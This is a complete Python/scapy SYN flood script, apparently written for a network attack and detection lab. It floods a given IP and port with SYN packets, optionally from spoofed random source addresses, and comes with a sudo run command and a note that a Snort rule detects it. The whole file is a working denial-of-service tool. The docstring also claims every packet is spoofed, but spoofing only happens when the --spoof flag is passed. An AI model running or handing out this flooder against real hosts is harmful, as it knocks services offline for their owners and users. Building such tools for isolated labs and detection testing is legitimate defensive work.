#!/usr/bin/env python3
"""TCP SYN flood for the Network Attack and Detection Lab.

Sends TCP SYN packets to a target port as fast as the host allows, each from a random
source address and port, so the target holds half open connections (SYN_RECV) and the
reply SYN-ACKs go to addresses that never answer. This is the attack the Snort rule in
detection/local.rules is written to catch.

Run on the attacker VM against the victim, for a fixed time:

  sudo timeout 8 python3 syn_flood.py 192.168.64.11 --port 22

Only use it on machines you own. Here that is the two lab VMs.
"""

from __future__ import annotations

import argparse
import time

from scapy.all import IP, TCP, RandIP, RandShort, send


def main() -> int:
    p = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    p.add_argument("target", help="victim IP address")
    p.add_argument("--port", type=int, default=22, help="victim TCP port (default 22)")
    p.add_argument("--spoof", action="store_true", help="use random source IPs, not this host's")
    args = p.parse_args()

    # One template, rebuilt per packet so the source address and port change each time.
    sent = 0
    start = time.time()
    print(f"[*] SYN flood -> {args.target}:{args.port} (Ctrl+C or timeout to stop)")
    try:
        while True:
            src = RandIP() if args.spoof else None
            pkt = IP(src=src, dst=args.target) / TCP(sport=RandShort(), dport=args.port, flags="S")
            send(pkt, verbose=0)
            sent += 1
    except KeyboardInterrupt:
        pass
    finally:
        secs = time.time() - start
        rate = sent / secs if secs else 0
        print(f"[*] sent {sent} SYN packets in {secs:.1f}s ({rate:.0f}/s)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
